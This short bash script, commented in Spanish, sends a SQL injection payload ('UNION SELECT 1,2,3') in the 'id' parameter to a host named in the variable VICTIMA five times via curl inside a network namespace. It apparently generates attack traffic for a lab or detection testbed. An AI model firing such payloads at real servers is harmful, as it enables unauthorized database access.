#!/usr/bin/env bash
# Inyección SQL contra el parámetro id del servidor HTTP.
set -euo pipefail
source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"

for _ in $(seq 1 5); do
  ns ext curl -s -m 3 -o /dev/null \
    "http://$VICTIMA/?id=1%20UNION%20SELECT%201,2,3" || true
  sleep 0.2
done
